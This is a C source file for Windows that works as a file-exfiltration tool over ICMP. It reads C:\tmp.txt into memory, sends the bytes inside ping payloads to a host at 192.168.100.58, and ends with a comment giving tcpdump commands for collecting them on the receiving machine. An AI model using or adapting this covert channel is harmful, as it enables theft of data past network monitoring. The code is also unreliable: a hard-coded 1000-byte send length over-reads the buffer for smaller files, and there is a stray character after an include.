#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <iphlpapi.h>
#include <icmpapi.h>.
#include "modules.h"
#include <stdint.h>
#include <fileapi.h>

// Need to link with Iplhlapi.lib
#pragma comment(lib, "IPHLPAPI.lib")
#pragma comment(lib, "Ws2_32.lib")

int main()
{
    HANDLE hIcmpFile;

    hIcmpFile = IcmpCreateFile();
    if (hIcmpFile == INVALID_HANDLE_VALUE) {
        printf("Unable to open handle.\n");
        printf("IcmpCreatefile returned error: %ld\n", GetLastError());
        return -1;
    }
    
    printf("Handle created.\n");



    const char* icmpMSG = "HELLOOOOO";
    
    const char* filePath = "C:\\tmp.txt";
    HANDLE hFile = CreateFileA(
        filePath,
        GENERIC_READ,
        FILE_SHARE_READ,
        NULL,
        OPEN_EXISTING,
        FILE_ATTRIBUTE_NORMAL,
        NULL
    );
    if (hFile == INVALID_HANDLE_VALUE) {
        printf("CreateFileA failed: %lu\n", GetLastError());
        return -1;
    }
    LARGE_INTEGER file_size;
    if (!GetFileSizeEx(hFile, &file_size)) {
        printf("GetFileSizeEx failed: %lu\n", GetLastError());
        CloseHandle(hFile);
        return -1;
    }
    /* Check for empty file or size exceeding single-packet limit (1472 bytes) */
    
    
    if(file_size.QuadPart <= 0 || file_size.QuadPart > 1472) {
        printf("File size %lld out of single-packet range (1..1472)\n", file_size.QuadPart);
        CloseHandle(hFile);
        return -1;
    }
    
    DWORD size_to_read = (DWORD)file_size.QuadPart;
    HANDLE hHeap = GetProcessHeap();
    uint8_t* buf = (uint8_t*)HeapAlloc(hHeap, 0, size_to_read);
    if (!buf) {
        printf("HeapAlloc failed: %lu\n", GetLastError());
        CloseHandle(hFile);
        return -1;
    }
    DWORD total_read = 0;
    while (total_read < size_to_read) {
        DWORD bytes_read = 0;
        BOOL ok = ReadFile(
            hFile,
            buf + total_read,
            size_to_read - total_read,
            &bytes_read,
            NULL
        );
        if (!ok || bytes_read == 0) {
            printf("ReadFile failed or hit early EOF: %lu\n", GetLastError());
            HeapFree(hHeap, 0, buf);
            CloseHandle(hFile);
            return -1;
        }
        total_read += bytes_read;
    }
    
    SendIcmpPayload(hIcmpFile, "192.168.100.58", buf, 1000);
    CloseHandle(hFile);

    /*
    receive using tcpdump on ubuntu
        sudo tcpdump -i ens33 -nn -A -s0 icmp and 'icmp[icmptype] = icmp-echo'    # get all the ascii
        sudo tcpdump -i eth0 -nn -XX -s0 icmp and 'icmp[icmptype] = icmp-echo'    # get all packet info
    */


    return 0;
}
